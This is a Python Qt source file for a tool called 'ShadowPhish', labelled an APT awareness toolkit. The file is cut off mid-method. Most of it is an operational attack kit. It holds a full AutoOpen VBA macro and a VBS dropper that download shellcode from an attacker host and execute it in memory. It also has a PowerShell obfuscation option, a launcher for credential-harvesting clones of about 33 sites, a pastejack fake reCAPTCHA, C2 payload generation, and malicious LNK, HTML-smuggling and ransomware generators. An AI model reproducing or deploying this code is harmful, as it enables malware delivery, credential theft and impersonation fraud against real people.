from PySide2.QtWidgets import (
    QApplication, QMainWindow, QWidget, QTabWidget, QVBoxLayout, QLabel,
    QComboBox, QPushButton, QLineEdit, QTextEdit, QMessageBox, QCheckBox, QFileDialog
)
from PySide2.QtGui import QPixmap
from PySide2.QtWidgets import QLabel
from PySide2.QtGui import QPalette, QColor
from PySide2.QtCore import Qt, QTimer
import sys
import os
import subprocess
import threading
import socket

# Ensure the root directory is in the system path
BASE_DIR = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
if BASE_DIR not in sys.path:
    sys.path.insert(0, BASE_DIR)

from frontend.splash_screen import ShadowPhishSplash
from frontend.theme import apply_dark_theme
from frontend.diagnostics import startup_guard
from backend import common



class DarkThemeApp(QMainWindow):
    def __init__(self, lang_code="en-us", translations=None):
        super().__init__()
        self.lang = lang_code
        self.translations = translations or {}
        self.face_image_path = ""
        self.target_video_path = ""
        self.setWindowTitle("ShadowPhish - APT Awareness Toolkit")
        self.setGeometry(100, 100, 1000, 700)

        self.tabs = QTabWidget()
        self.setCentralWidget(self.tabs)

        self.create_tabs()
        self.set_dark_theme()

    def create_tabs(self):
        self.artifacts_tab = QWidget()
        self.phishing_tab = QWidget()
        self.deepfake_tab = QWidget()
        self.c2_tab = QWidget()
        self.apt_tab = QWidget()
        self.gsm_tab = QWidget()
        self.lnk_tab = QWidget()
        self.htmlsm_tab = QWidget()
        self.ransomware_tab = QWidget()
        self.decryptor_tab = QWidget()
        self.qrcode_tab = QWidget()

        self.tabs.addTab(self.artifacts_tab, "Generate Malicious Artifacts")
        self.tabs.addTab(self.phishing_tab, "Phishing and Spear-Phishing")
        self.tabs.addTab(self.deepfake_tab, "Deepfake and Deepvoice Awareness")
        self.tabs.addTab(self.c2_tab, "Simulated C2")
        self.tabs.addTab(self.gsm_tab, "Smishing and Vishing")
        self.tabs.addTab(self.apt_tab, "APT Templates")
        self.tabs.addTab(self.ransomware_tab, "Ransomware Simulator")
        self.tabs.addTab(self.decryptor_tab, "Decrypt Ransomware")
        self.tabs.addTab(self.qrcode_tab, "QR Code Phishing")

        # --- Tab Generate Malicious Artifacts ---
        layout = QVBoxLayout()

        # Malicious PDF
        layout.addWidget(QLabel("Add URL for Malicious PDF:"))
        self.pdf_input = QTextEdit()
        layout.addWidget(self.pdf_input)
        self.pdf_btn = QPushButton("Generate PDF")
        self.pdf_btn.clicked.connect(self.generate_pdf)
        layout.addWidget(self.pdf_btn)

        # Word Macro
        layout.addWidget(QLabel("VBA Code for Word Macro:"))
        self.macro_input = QTextEdit()
        layout.addWidget(self.macro_input)
        self.macro_btn = QPushButton("Generate DOCX with Macro")
        self.fill_macro_btn = QPushButton("Fill Default Macro")
        self.fill_macro_btn.clicked.connect(self.fill_macro_template)
        layout.addWidget(self.fill_macro_btn)
        self.macro_btn.clicked.connect(self.generate_macro)
        layout.addWidget(self.macro_btn)

        # PowerShell with evasion options
        layout.addWidget(QLabel("PowerShell Payload:"))
        self.ps_input = QTextEdit()
        layout.addWidget(self.ps_input)

        self.ps_base64_checkbox = QCheckBox("Encode in Base64")
        self.ps_varsub_checkbox = QCheckBox("Variable Substitution")
        self.ps_concat_checkbox = QCheckBox("String Concatenation")
        self.ps_iex_checkbox = QCheckBox("Use IEX")
        self.ps_compress_checkbox = QCheckBox("Compression + Decompression")

        layout.addWidget(self.ps_base64_checkbox)
        layout.addWidget(self.ps_varsub_checkbox)
        layout.addWidget(self.ps_concat_checkbox)
        layout.addWidget(self.ps_iex_checkbox)
        layout.addWidget(self.ps_compress_checkbox)

        self.ps_btn = QPushButton("Generate PS1")
        self.ps_btn.clicked.connect(self.generate_ps1)
        layout.addWidget(self.ps_btn)

        # VBS with remote shellcode
        self.vbs_remote_btn = QPushButton("Generate Remote VBS + Start Server")
        self.vbs_remote_btn.clicked.connect(self.generate_vbs_remote)
        layout.addWidget(self.vbs_remote_btn)

        self.artifacts_tab.setLayout(layout)

        # --- Tab Phishing & Spear-Phishing ---
        phishing_layout = QVBoxLayout()

        # Prebuilt phishing pages
        self.site_selector = QComboBox()
        self.site_selector.addItems([
            "Facebook", "Instagram", "Google", "Microsoft", "Netflix", "Paypal", "Steam", "Twitter", "Playstation",
            "Tiktok", "Mediafire", "Twitch", "Pinterest", "Snapchat", "Linkedin", "Ebay", "Quora", "Protonmail",
            "Spotify", "Reddit", "Adobe", "Gitlab", "DeviantArt", "Badoo", "Origin", "DropBox", "Yahoo",
            "Wordpress", "Yandex", "StackoverFlow", "Vk", "XBOX", "Github"
        ])
        phishing_layout.addWidget(self.site_selector)

        self.launch_phish_btn = QPushButton("Launch Phishing Site")
        self.launch_phish_btn.clicked.connect(self.start_phish_server)
        phishing_layout.addWidget(self.launch_phish_btn)

        self.phish_url_label = QLabel("Phishing URL will appear here...")
        phishing_layout.addWidget(self.phish_url_label)

        phishing_layout.addWidget(QLabel("Collected Credentials:"))
        self.creds_output = QTextEdit()
        self.creds_output.setReadOnly(True)
        phishing_layout.addWidget(self.creds_output)

        self.phishing_tab.setLayout(phishing_layout)

        # --- Fake Recaptcha (Pastejack) ---
        phishing_layout.addWidget(QLabel("Generate Fake Recaptcha with Auto CTRL+C:"))
        self.recaptcha_btn = QPushButton("Generate Fake Recaptcha")
        self.recaptcha_btn.clicked.connect(self.generate_fake_recaptcha)
        phishing_layout.addWidget(self.recaptcha_btn)

        self.phishing_tab.setLayout(phishing_layout)

        # --- Tab Deepfake & Deepvoice Awareness ---
        deepfake_layout = QVBoxLayout()

        # Deepfake Video
        deepfake_layout.addWidget(QLabel("Generate Face Swap Video (Deepfake):"))

        self.source_img_btn = QPushButton("Select Face Image (Source)")
        self.source_img_btn.clicked.connect(self.select_face_image)
        deepfake_layout.addWidget(self.source_img_btn)

        self.target_video_btn = QPushButton("Select Target Video (with Face)")
        self.target_video_btn.clicked.connect(self.select_target_video)
        deepfake_layout.addWidget(self.target_video_btn)

        self.run_deepfake_btn = QPushButton("Start Deepfake with FaceFusion")
        self.run_deepfake_btn.clicked.connect(self.run_deepfake_generator)
        deepfake_layout.addWidget(self.run_deepfake_btn)

        self.deepfake_status = QLabel("No deepfake generated yet.")
        deepfake_layout.addWidget(self.deepfake_status)

        self.run_deepfake_btn = QPushButton("Start Deepfake")
        self.run_deepfake_btn.clicked.connect(self.run_deepfake_generator)
        deepfake_layout.addWidget(self.run_deepfake_btn)

        self.deepfake_status = QLabel("No video processed yet.")
        deepfake_layout.addWidget(self.deepfake_status)

        # Deep Voice
        deepfake_layout.addWidget(QLabel("Generate Cloned Voice (DeepVoice):"))
        self.voice_input = QTextEdit()
        deepfake_layout.addWidget(self.voice_input)

        self.voice_selector = QComboBox()
        self.voice_selector.addItems(["Obama", "Elon Musk", "Generic", "Trained"])
        deepfake_layout.addWidget(self.voice_selector)

        self.voice_btn = QPushButton("Generate Cloned Voice")
        self.voice_btn.clicked.connect(self.generate_deepvoice_audio)
        deepfake_layout.addWidget(self.voice_btn)

        self.deepvoice_status = QLabel("No audio generated yet.")
        deepfake_layout.addWidget(self.deepvoice_status)

        self.deepfake_tab.setLayout(deepfake_layout)


        # System type selection
        c2_layout = QVBoxLayout()
        self.c2_os_selector = QComboBox()
        self.c2_os_selector.addItems(["Windows", "Linux", "macOS"])
        self.c2_os_selector.setToolTip("Type of payload/target system")
        c2_layout.addWidget(QLabel("Target Operating System:"))
        c2_layout.addWidget(self.c2_os_selector)

        # Platform selector
        self.c2_platform_selector = QComboBox()
        self.c2_platform_selector.addItems(["Windows", "Linux", "macOS"])
        self.c2_platform_selector.setCurrentText("Windows")
        c2_layout.addWidget(QLabel("Select Payload Platform:"))
        c2_layout.addWidget(self.c2_platform_selector)

        # IP and Port Inputs
        self.c2_ip_input = QLineEdit()
        self.c2_ip_input.setPlaceholderText("Listener IP (e.g., 127.0.0.1)")
        c2_layout.addWidget(self.c2_ip_input)

        self.c2_port_input = QLineEdit()
        self.c2_port_input.setPlaceholderText("Port (e.g., 4444)")
        c2_layout.addWidget(self.c2_port_input)

        # Payload generation button
        self.generate_payload_btn = QPushButton("Generate Payload and Compile")
        self.generate_payload_btn.clicked.connect(self.generate_c2_payload)
        c2_layout.addWidget(self.generate_payload_btn)

        # Output terminal
        self.c2_terminal = QTextEdit()
        self.c2_terminal.setReadOnly(True)
        c2_layout.addWidget(self.c2_terminal)

        # Quick commands
        self.cmd_buttons = []
        self.cmds_container = QWidget()
        self.cmds_layout = QVBoxLayout()
        self.cmds_container.setLayout(self.cmds_layout)
        c2_layout.addWidget(self.cmds_container)

        # Manual command input
        self.manual_cmd = QLineEdit()
        self.manual_cmd.setPlaceholderText("Enter a manual command...")
        c2_layout.addWidget(self.manual_cmd)

        self.send_cmd_btn = QPushButton("Send Command")
        self.send_cmd_btn.clicked.connect(lambda: self.send_c2_command(self.manual_cmd.text()))
        c2_layout.addWidget(self.send_cmd_btn)

        self.c2_tab.setLayout(c2_layout)

        # Socket and payload section
        self.listener_socket = None
        self.client_socket = None

        # APT selector

        apt_layout = QVBoxLayout()

        apt_layout.addWidget(QLabel("Select APT Group:"))
        self.apt_selector = QComboBox()
        self.apt_selector.addItems(["APT29", "FIN7", "APT41"])
        apt_layout.addWidget(self.apt_selector)

        # Button to generate template
        self.generate_apt_btn = QPushButton("Generate Attack Chain")
        self.generate_apt_btn.clicked.connect(self.generate_apt_chain)
        apt_layout.addWidget(self.generate_apt_btn)

        # Template visualization
        self.apt_output = QTextEdit()
        self.apt_output.setReadOnly(True)
        apt_layout.addWidget(self.apt_output)

        # Status
        self.apt_status = QLabel("Status: Waiting for selection.")
        apt_layout.addWidget(self.apt_status)

        self.apt_tab.setLayout(apt_layout)

        # GSM Layout
        gsm_layout = QVBoxLayout()
        gsm_layout.addWidget(QLabel("Target Number (with country code):"))
        self.gsm_number_input = QLineEdit()
        self.gsm_number_input.setPlaceholderText("+5511999999999")
        gsm_layout.addWidget(self.gsm_number_input)

        # Choose type: Smishing or Vishing
        self.gsm_type_selector = QComboBox()
        self.gsm_type_selector.addItems(["Smishing (SMS)", "Vishing (Call)"])
        gsm_layout.addWidget(QLabel("Delivery Type:"))
        gsm_layout.addWidget(self.gsm_type_selector)

        # --- Twilio Authentication ---
        gsm_layout.addWidget(QLabel("Twilio Account SID:"))
        self.twilio_sid_input = QLineEdit()
        gsm_layout.addWidget(self.twilio_sid_input)

        gsm_layout.addWidget(QLabel("Twilio Auth Token:"))
        self.twilio_token_input = QLineEdit()
        self.twilio_token_input.setEchoMode(QLineEdit.Password)
        gsm_layout.addWidget(self.twilio_token_input)

        gsm_layout.addWidget(QLabel("Sender Number (From):"))
        self.twilio_from_input = QLineEdit()
        self.twilio_from_input.setPlaceholderText("+15017122661")
        gsm_layout.addWidget(self.twilio_from_input)

        # SMS message body
        gsm_layout.addWidget(QLabel("SMS Message Body:"))
        self.gsm_msg_input = QTextEdit()
        gsm_layout.addWidget(self.gsm_msg_input)

        # Audio upload
        gsm_layout.addWidget(QLabel("Audio for Call (URL or local upload):"))
        self.gsm_audio_path = QLineEdit()
        self.gsm_audio_path.setPlaceholderText("https://domain.com/audio.mp3 or choose below")
        gsm_layout.addWidget(self.gsm_audio_path)

        self.gsm_audio_browse = QPushButton("Select Audio File")
        self.gsm_audio_browse.clicked.connect(self.select_audio_file)
        gsm_layout.addWidget(self.gsm_audio_browse)

        self.gsm_dryrun_checkbox = QCheckBox("Dry-run (simulate, do NOT actually send)")
        self.gsm_dryrun_checkbox.setChecked(True)
        gsm_layout.addWidget(self.gsm_dryrun_checkbox)

        # Send button
        self.gsm_send_btn = QPushButton("Send")
        self.gsm_send_btn.clicked.connect(self.send_gsm_action)
        gsm_layout.addWidget(self.gsm_send_btn)

        self.gsm_status = QLabel("Status: Waiting for action...")
        gsm_layout.addWidget(self.gsm_status)

        self.gsm_tab.setLayout(gsm_layout)

        # LNK Generator

        self.lnk_tab = QWidget()
        self.tabs.addTab(self.lnk_tab, "Malicious LNK Generator")

        lnk_layout = QVBoxLayout()

        lnk_layout.addWidget(QLabel("Path to Executable or Script (Payload):"))
        self.lnk_payload_input = QLineEdit()
        lnk_layout.addWidget(self.lnk_payload_input)

        lnk_layout.addWidget(QLabel("Shortcut Name (.lnk):"))
        self.lnk_name_input = QLineEdit()
        self.lnk_name_input.setPlaceholderText("example.lnk")
        lnk_layout.addWidget(self.lnk_name_input)

        lnk_layout.addWidget(QLabel("Custom Icon (optional):"))
        self.lnk_icon_input = QLineEdit()
        lnk_layout.addWidget(self.lnk_icon_input)

        self.lnk_icon_browse = QPushButton("Select Icon (.ico)")
        self.lnk_icon_browse.clicked.connect(self.select_icon_file)
        lnk_layout.addWidget(self.lnk_icon_browse)

        lnk_layout.addWidget(QLabel("Save Location for Shortcut:"))
        self.lnk_output_dir = QLineEdit()
        lnk_layout.addWidget(self.lnk_output_dir)

        self.lnk_dir_browse = QPushButton("Select Output Folder")
        self.lnk_dir_browse.clicked.connect(self.select_output_folder)
        lnk_layout.addWidget(self.lnk_dir_browse)

        self.lnk_hidden_checkbox = QCheckBox("Run in hidden mode")
        lnk_layout.addWidget(self.lnk_hidden_checkbox)

        self.lnk_generate_btn = QPushButton("Generate Malicious Shortcut")
        self.lnk_generate_btn.clicked.connect(self.generate_lnk_malware)
        lnk_layout.addWidget(self.lnk_generate_btn)

        self.lnk_status = QLabel("Status: Waiting for action...")
        lnk_layout.addWidget(self.lnk_status)

        self.lnk_tab.setLayout(lnk_layout)

        # --- HTML Smuggling Tab ---
        self.htmlsm_tab = QWidget()
        self.tabs.addTab(self.htmlsm_tab, "HTML Smuggling")

        htmlsm_layout = QVBoxLayout()

        htmlsm_layout.addWidget(QLabel("Select File to Embed (will be converted to Base64):"))
        self.htmlsm_file_input = QLineEdit()
        htmlsm_layout.addWidget(self.htmlsm_file_input)

        self.htmlsm_browse_btn = QPushButton("Select File")
        self.htmlsm_browse_btn.clicked.connect(self.select_htmlsm_file)
        htmlsm_layout.addWidget(self.htmlsm_browse_btn)

        htmlsm_layout.addWidget(QLabel("Image URL (optional):"))
        self.htmlsm_image_url = QLineEdit()
        self.htmlsm_image_url.setPlaceholderText("https://example.com/image.jpg")
        htmlsm_layout.addWidget(self.htmlsm_image_url)

        htmlsm_layout.addWidget(QLabel("Download Filename:"))
        self.htmlsm_output_filename = QLineEdit()
        self.htmlsm_output_filename.setText("malicious_file.iso")
        htmlsm_layout.addWidget(self.htmlsm_output_filename)

        self.htmlsm_generate_btn = QPushButton("Generate HTML Smuggling")
        self.htmlsm_generate_btn.clicked.connect(self.generate_htmlsm)
        htmlsm_layout.addWidget(self.htmlsm_generate_btn)

        htmlsm_layout.addWidget(QLabel("Delivery Mode:"))
        self.htmlsm_mode_selector = QComboBox()
        self.htmlsm_mode_selector.addItems(["Click on Image", "Automatic Download"])
        htmlsm_layout.addWidget(self.htmlsm_mode_selector)

        self.htmlsm_status = QLabel("Status: Waiting for action...")
        htmlsm_layout.addWidget(self.htmlsm_status)

        self.htmlsm_open_btn = QPushButton("Open in Browser")
        self.htmlsm_open_btn.setEnabled(False)
        self.htmlsm_open_btn.clicked.connect(self.open_htmlsm_in_browser)
        htmlsm_layout.addWidget(self.htmlsm_open_btn)

        self.htmlsm_tab.setLayout(htmlsm_layout)


        # --- Ransomware Simulator Tab ---
        ransom_layout = QVBoxLayout()

        ransom_layout.addWidget(QLabel("Ransomware Name:"))
        self.ransomware_name_input = QLineEdit()
        self.ransomware_name_input.setPlaceholderText("E.g.: SimRansom")
        ransom_layout.addWidget(self.ransomware_name_input)

        ransom_layout.addWidget(QLabel("Key (free text, used for RC4/XOR):"))
        self.ransomware_key_input = QLineEdit()
        self.ransomware_key_input.setPlaceholderText("E.g.: TopSecret123")
        ransom_layout.addWidget(self.ransomware_key_input)

        ransom_layout.addWidget(QLabel("Cipher for simulation:"))
        self.ransomware_cipher_selector = QComboBox()
        self.ransomware_cipher_selector.addItems(["RC4", "XOR"])
        ransom_layout.addWidget(self.ransomware_cipher_selector)

        ransom_layout.addWidget(QLabel("Target Operating System (where the ransomware will run):"))
        self.ransomware_os_selector = QComboBox()
        self.ransomware_os_selector.addItems(["Windows", "Linux"])
        ransom_layout.addWidget(self.ransomware_os_selector)

        self.ransomware_generate_btn = QPushButton("Generate Ransomware Simulator")
        self.ransomware_generate_btn.clicked.connect(self.generate_sim_ransomware)
        ransom_layout.addWidget(self.ransomware_generate_btn)

        self.ransom_status = QLabel("Status: Waiting for generation...")
        ransom_layout.addWidget(self.ransom_status)

        self.ransomware_tab.setLayout(ransom_layout)

        # --- Ransomware Decryptor Tab ---
        decrypt_layout = QVBoxLayout()

        decrypt_layout.addWidget(QLabel("Decryptor Name:"))
        self.decryptor_name_input = QLineEdit()
        decrypt_layout.addWidget(self.decryptor_name_input)

        decrypt_layout.addWidget(QLabel("Key used in the attack (same as ransomware):"))
        self.decryptor_key_input = QLineEdit()
        self.decryptor_key_input.setPlaceholderText("E.g.: TopSecret123")
        decrypt_layout.addWidget(self.decryptor_key_input)

        decrypt_layout.addWidget(QLabel("Cipher used:"))
        self.decryptor_cipher_selector = QComboBox()
        self.decryptor_cipher_selector.addItems(["RC4", "XOR"])
        decrypt_layout.addWidget(self.decryptor_cipher_selector)

        decrypt_layout.addWidget(QLabel("Target Operating System (to compile the decryptor):"))
        self.decryptor_os_selector = QComboBox()
        self.decryptor_os_selector.addItems(["Windows", "Linux"])
        decrypt_layout.addWidget(self.decryptor_os_selector)

        self.decryptor_generate_btn = QPushButton("Generate Decryptor")
        self.decryptor_generate_btn.clicked.connect(self.generate_sim_decryptor)
        decrypt_layout.addWidget(self.decryptor_generate_btn)

        self.decryptor_status = QLabel("Status: Waiting for generation...")
        decrypt_layout.addWidget(self.decryptor_status)

        self.decryptor_tab.setLayout(decrypt_layout)

        # --- QR Code Phishing Tab ---
        qr_layout = QVBoxLayout()

        qr_layout.addWidget(QLabel("Destination URL (phishing page):"))
        self.qr_url_input = QLineEdit()
        self.qr_url_input.setPlaceholderText("E.g.: http://192.168.0.5:8080/login")
        qr_layout.addWidget(self.qr_url_input)

        self.qr_generate_btn = QPushButton("Generate QR Code")
        self.qr_generate_btn.clicked.connect(self.generate_phishing_qrcode)
        qr_layout.addWidget(self.qr_generate_btn)

        self.qr_image_label = QLabel()
        self.qr_image_label.setAlignment(Qt.AlignCenter)
        qr_layout.addWidget(self.qr_image_label)

        self.qr_save_btn = QPushButton("Save QR Code as PNG")
        self.qr_save_btn.setEnabled(False)
        self.qr_save_btn.clicked.connect(self.save_qrcode_image)
        qr_layout.addWidget(self.qr_save_btn)

        self.qrcode_tab.setLayout(qr_layout)


    def set_dark_theme(self):
        # 仅设置 QPalette 在 Windows 默认样式下对多数控件无效，
        # 必须切到 Fusion 并叠加 QSS，深色才会真正生效。
        apply_dark_theme(QApplication.instance())

     # Placeholders for the buttons — insert your code here when needed
    def generate_pdf(self):
        host = self.pdf_input.toPlainText().strip()
        if not host:
            QMessageBox.warning(self, "Error", "Please enter the URL for the malicious PDF.")
            return

        try:
            common.ensure_dirs()
            filename = os.path.join(common.OUTPUTS_DIR, "badphish.pdf")
            with open(filename, "wb") as file:
                file.write(common.build_pdf(host))
            QMessageBox.information(self, "Success", f"Malicious PDF saved as {filename}!")

        except Exception as e:
            QMessageBox.critical(self, "Error", f"Error generating PDF:\n{str(e)}")

    def fill_macro_template(self):
        from PySide2.QtWidgets import QInputDialog

        url, ok1 = QInputDialog.getText(self, "Shellcode URL", "Enter the shellcode URL:")
        if not ok1 or not url:
            return

        path, ok2 = QInputDialog.getText(self, "Save Path", "Enter the path (e.g., C:\\Users\\Public\\shellcode.bin):")
        if not ok2 or not path:
            return

        vba_code = f'''Private Declare PtrSafe Function VirtualAlloc Lib "kernel32" (ByVal lpAddress As LongPtr, ByVal dwSize As Long, ByVal flAllocationType As Long, ByVal flProtect As Long) As LongPtr
Private Declare PtrSafe Function RtlMoveMemory Lib "kernel32" (ByVal Destination As LongPtr, ByRef Source As Any, ByVal Length As Long) As Long
Private Declare PtrSafe Function CreateThread Lib "kernel32" (ByVal lpThreadAttributes As Long, ByVal dwStackSize As Long, ByVal lpStartAddress As LongPtr, ByVal lpParameter As Long, ByVal dwCreationFlags As LongPtr, ByRef lpThreadId As Long) As LongPtr

Sub AutoOpen()
    RunShellcode
End Sub

Sub RunShellcode()
    Dim shellcodePath As String
    shellcodePath = "{path}"
    
    If DownloadFile("{url}/shellcode.bin", shellcodePath) Then
        ExecuteShellcode shellcodePath
    End If
End Sub

Function DownloadFile(URL As String, filePath As String) As Boolean
    Dim objXMLHTTP As Object
    Dim objADOStream As Object
    
    On Error Resume Next
    Set objXMLHTTP = CreateObject("MSXML2.XMLHTTP")
    objXMLHTTP.Open "GET", URL, False
    objXMLHTTP.Send
    
    If objXMLHTTP.Status = 200 Then
        Set objADOStream = CreateObject("ADODB.Stream")
        objADOStream.Type = 1
        objADOStream.Open
        objADOStream.Write objXMLHTTP.ResponseBody
        objADOStream.SaveToFile filePath, 2
        objADOStream.Close
        DownloadFile = True
    Else
        DownloadFile = False
    End If

    On Error GoTo 0
    Set objXMLHTTP = Nothing
    Set objADOStream = Nothing
End Function

Sub ExecuteShellcode(filePath As String)
    Dim sc() As Byte
    Dim addr As LongPtr
    
    sc = ReadBinFile(filePath)
    
    If UBound(sc) < 0 Then Exit Sub
    
    addr = VirtualAlloc(0, UBound(sc) + 1, &H1000 Or &H2000, &H40)
    
    RtlMoveMemory addr, sc(0), UBound(sc) + 1
    
    CreateThread 0, 0, addr, 0, 0, 0
End Sub

Function ReadBinFile(filePath As String) As Byte()
    Dim fileNum As Integer
    Dim fileSize As Long
    Dim fileData() As Byte
    
    If Dir(filePath) = "" Then Exit Function
    
    fileNum = FreeFile
    Open filePath For Binary As #fileNum
    fileSize = LOF(fileNum)
    
    If fileSize = 0 Then
        Close #fileNum
        Exit Function
    End If
    
    ReDim fileData(fileSize - 1)
    Get #fileNum, , fileData
    Close #fileNum
    
    ReadBinFile = fileData
End Function'''

        self.macro_input.setPlainText(vba_code)
        QMessageBox.information(self, "Default Macro", "VBA code filled successfully!")

    def generate_macro(self):
        content = self.macro_input.toPlainText().strip()

        if not content:
            QMessageBox.warning(self, "Warning", "The macro field is empty.")
            return

        try:
            filename = "macro_payload.vba"
            with open(filename, "w", encoding="utf-8") as f:
                f.write(content)
            QMessageBox.information(self, "Macro", f"VBA document saved as '{filename}'.")

        except Exception as e:
            QMessageBox.critical(self, "Error", f"An error occurred while saving the file:\n{str(e)}")


    def generate_ps1(self):
        raw_code = self.ps_input.toPlainText().strip()
        use_b64 = self.ps_base64_checkbox.isChecked()
        use_vars = self.ps_varsub_checkbox.isChecked()
        use_concat = self.ps_concat_checkbox.isChecked()
        use_iex = self.ps_iex_checkbox.isChecked()
        use_compress = self.ps_compress_checkbox.isChecked()

        if not raw_code:
            QMessageBox.warning(self, "Alert", "Please enter a PowerShell script.")
            return

        try:
            result = common.build_ps1(
                raw_code, use_b64, use_vars, use_concat, use_iex, use_compress
            )
            common.ensure_dirs()
            filename = os.path.join(common.OUTPUTS_DIR, "payload_obfuscated.ps1")
            with open(filename, "w", encoding="utf-8") as f:
                f.write(result)

            QMessageBox.information(self, "Success", f"PowerShell script saved as '{filename}'.")

        except Exception as e:
            QMessageBox.critical(self, "Error", f"Error generating PS1:\n{str(e)}")


    def generate_vbs_remote(self):
        import http.server
        import socketserver
        import threading
        import shutil
        import functools
        from PySide2.QtWidgets import QInputDialog

        path, _ = QFileDialog.getOpenFileName(self, "Select Shellcode (.bin)", "", "BIN Files (*.bin)")
        if not path:
            return

        # Ask for IP and Port
        ip, ok1 = QInputDialog.getText(self, "Download IP", "Enter the IP to use in the VBS (e.g., 192.168.1.10):")
        if not ok1 or not ip:
            return

        port, ok2 = QInputDialog.getText(self, "Server Port", "Enter the HTTP server port (e.g., 8000):")
        if not ok2 or not port.isdigit():
            return
        port = int(port)

        try:
            # Copy shellcode.bin to the output folder
            common.ensure_dirs()
            bin_dest = os.path.join(common.OUTPUTS_DIR, "shellcode.bin")
            shutil.copy(path, bin_dest)

            # Create the VBS dropper
            vbs_code = f"""Set xHttp = CreateObject("MSXML2.XMLHTTP")
xHttp.Open "GET", "http://{ip}:{port}/shellcode.bin", False
xHttp.Send

If xHttp.Status = 200 Then
    Set stream = CreateObject("ADODB.Stream")
    stream.Type = 1
    stream.Open
    stream.Write xHttp.ResponseBody
    stream.SaveToFile "C:\\Users\\Public\\shellcode.bin", 2
    stream.Close
End If
"""

            vbs_path = os.path.join(common.OUTPUTS_DIR, "dropper.vbs")
            with open(vbs_path, "w", encoding="utf-8") as f:
                f.write(vbs_code)

            # Start the embedded HTTP server to serve the .bin file
            def start_server():
                handler = functools.partial(
                    http.server.SimpleHTTPRequestHandler, directory=common.OUTPUTS_DIR
                )
                with socketserver.TCPServer(("", port), handler) as httpd:
                    print(f"[*] HTTP server started at http://0.0.0.0:{port}")
                    httpd.serve_forever()

            thread = threading.Thread(target=start_server, daemon=True)
            thread.start()

            QMessageBox.information(self, "Success", f"VBS generated as 'dropper.vbs' and HTTP server running on port {port}.")

        except Exception as e:
            QMessageBox.critical(self, "Error", f"Error generating remote VBS:\n{str(e)}")

    def start_phish_server(self):
        import os
        import subprocess
        import random
        import threading
        import time

        site_name = self.site_selector.currentText().lower()
        site_path = common.phish_site_path(site_name)

        if not site_path:
            QMessageBox.critical(self, "Error",
                f"No phishing template for '{site_name}' and no generic fallback available.")
            return

        port = random.randint(8000, 8999)

        try:
            # Start PHP built-in server
            subprocess.Popen(
                ["php", "-S", f"0.0.0.0:{port}"],
                cwd=site_path,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL
            )

            url = f"http://127.0.0.1:{port}/"
            self.phish_url_label.setText(f"<b>Server Active (PHP):</b> <a href='{url}'>{url}</a>")
            self.phish_url_label.setOpenExternalLinks(True)

        except Exception as e:
            QMessageBox.critical(self, "Error", f"Failed to start PHP server:\n{str(e)}")
            return

        # Start monitoring usernames.txt
        self.cred_path = os.path.join(site_path, "usernames.txt")
        self.last_creds = ""
        self.timer = QTimer()
        self.timer.timeout.connect(self.check_credentials_file)
        self.timer.start(2000)  # every 2 seconds

    def check_credentials_file(self):
        if os.path.exists(self.cred_path):
            with open(self.cred_path, "r", encoding="utf-8") as f:
                content = f.read()
            if content != self.last_creds:
                self.creds_output.setPlainText(content)
                self.last_creds = content

    def generate_fake_recaptcha(self):
        import os
        import re
        import random
        import subprocess
        from PySide2.QtWidgets import QInputDialog, QMessageBox

        # Get payload from user input
        payload, ok = QInputDialog.getMultiLineText(self, "Payload", "Enter the payload to be copied:")
        if not ok or not payload.strip():
            return

        # OS selection
        systems = ["Windows", "Linux", "macOS"]
        system, ok = QInputDialog.getItem(self, "Target System", "Select the target system:", systems, editable=False)
        if not ok or not system:
            return

        # 把 reCAPTCHA 复制到 outputs 预览目录并注入 payload（不污染仓库源文件）
        try:
            preview_dir = common.build_fake_recaptcha(payload, system)
        except Exception as e:
            QMessageBox.critical(self, "Error", f"Failed to build recaptcha:\n{str(e)}")
            return

        # Start PHP server (serves the preview copy, not the tracked source)
        try:
            port = random.randint(8100, 8999)
            subprocess.Popen(
                ["php", "-S", f"0.0.0.0:{port}"],
                cwd=preview_dir,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL
            )

            url = f"http://127.0.0.1:{port}/"
            QMessageBox.information(self, "Fake Recaptcha", f"Server started at:\n{url}")
            self.phish_url_label.setText(f"<b>Fake Recaptcha</b> <a href='{url}'>{url}</a>")
            self.phish_url_label.setOpenExternalLinks(True)

        except Exception as e:
            QMessageBox.critical(self, "Error", f"Failed to start PHP server:\n{str(e)}")

    def generate_deepvoice_audio(self):
        import asyncio  
        import threading

        text = self.voice_input.toPlainText().strip()
        voice = self.voice_selector.currentText()

        voice_map = {
            "Obama": "en-US-GuyNeural",
            "Elon Musk": "en-US-AriaNeural",
            "Generic": "en-US-JennyNeural",
            "Trained": "en-GB-RyanNeural"
        }
        selected_voice = voice_map.get(voice, "en-US-GuyNeural")

        if not text:
            QMessageBox.warning(self, "Warning", "Please enter text to generate voice.")
            return

        def run_voice():
            asyncio.run(generate_cloned_voice(text, selected_voice))
            QTimer.singleShot(0, lambda: self.deepvoice_status.setText(
                "✅ Voice generated successfully: cloned_voice.mp3"))

        threading.Thread(target=run_voice).start()


    def select_face_image(self):
        from PySide2.QtWidgets import QFileDialog
        path, _ = QFileDialog.getOpenFileName(self, "Select Face Image", "", "Images (*.jpg *.jpeg *.png)")
        if path:
            self.face_image_path = path
            QMessageBox.information(self, "Image Selected", f"Face image loaded:\n{path}")

    def select_target_video(self):
        from PySide2.QtWidgets import QFileDialog
        path, _ = QFileDialog.getOpenFileName(self, "Select Target Video", "", "Videos (*.mp4 *.avi *.mov)")
        if path:
            self.target_video_path = path
            QMessageBox.information(self, "Video Selected", f"Target video loaded:\n{path}")

    def run_deepfake_generator(self):
        import subprocess
        import threading

        if not self.face_image_path or not self.target_video_path:
            QMessageBox.warning(self, "Error", "Please select both a face image and a target video.")
            return

        def execute():
            try:
                output_path = "deepfake_output.mp4"
                command = [
                    "facefusion",
                    "--source", self.face_image_path,
                    "--target", self.target_video_path,
                    "--output", output_path,
                    "--skip-download"  # if models are already downloaded
                ]
                result = subprocess.run(command, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)

                if result.returncode == 0:
                    QTimer.singleShot(0, lambda: self.deepfake_status.setText(
                        f"✅ Deepfake successfully generated: {output_path}"))
                else:
                    QTimer.singleShot(0, lambda: self.deepfake_status.setText(
                        f"❌ Error generating deepfake:\n{result.stderr}"))

            except Exception as e:
                QTimer.singleShot(0, lambda: self.deepfake_status.setText(
                    f"Unexpected error: {str(e)}"))

